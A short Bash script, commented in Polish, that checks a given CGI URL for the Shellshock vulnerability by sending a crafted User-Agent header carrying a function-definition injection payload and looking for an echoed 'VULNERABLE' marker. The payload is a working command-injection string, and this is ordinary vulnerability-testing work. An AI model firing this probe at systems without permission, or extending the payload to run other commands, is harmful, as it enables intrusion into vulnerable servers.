#!/bin/bash

# Adres URL do przetestowania (np. http://target.com/cgi-bin/status)
TARGET="$1"

# Sprawdź, czy podano adres
if [ -z "$TARGET" ]; then
    echo "Użycie: $0 <URL>"
    exit 1
fi

echo "[*] Testowanie podatności Shellshock na $TARGET"

# Payload testujący (wypisze 'VULNERABLE' jeśli serwer jest podatny)
RESPONSE=$(curl -s -A '() { :; }; echo; echo VULNERABLE' "$TARGET")

if echo "$RESPONSE" | grep -q "VULNERABLE"; then
    echo "[+] Serwer jest podatny na Shellshock!"
else
    echo "[-] Wygląda na to, że serwer NIE jest podatny."
fi
